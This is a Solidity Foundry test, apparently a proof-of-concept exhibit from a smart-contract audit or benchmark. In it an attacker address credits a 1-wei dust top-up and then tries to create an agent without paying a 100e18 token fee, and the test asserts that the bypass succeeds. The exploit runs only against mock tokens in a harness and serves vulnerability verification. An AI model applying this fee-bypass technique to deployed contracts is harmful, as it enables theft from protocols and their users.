// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();

        // Attacker performs a dust top-up of 1 wei
        vm.startPrank(attacker);
        mockToken.mint(attacker, 1);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        // Dust was credited (matching transfer happened)
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 1, "dust not credited");

        // Attempt to create agent using the inflated credit; fee is 100e18
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken)) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }

        // Harmful outcome: attacker creates agent without paying the fee.
        // If the code is safe (fee always pulled via payWithERC20), this fails.
        assertTrue(ok, "No vulnerability: fee bypass did not occur");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
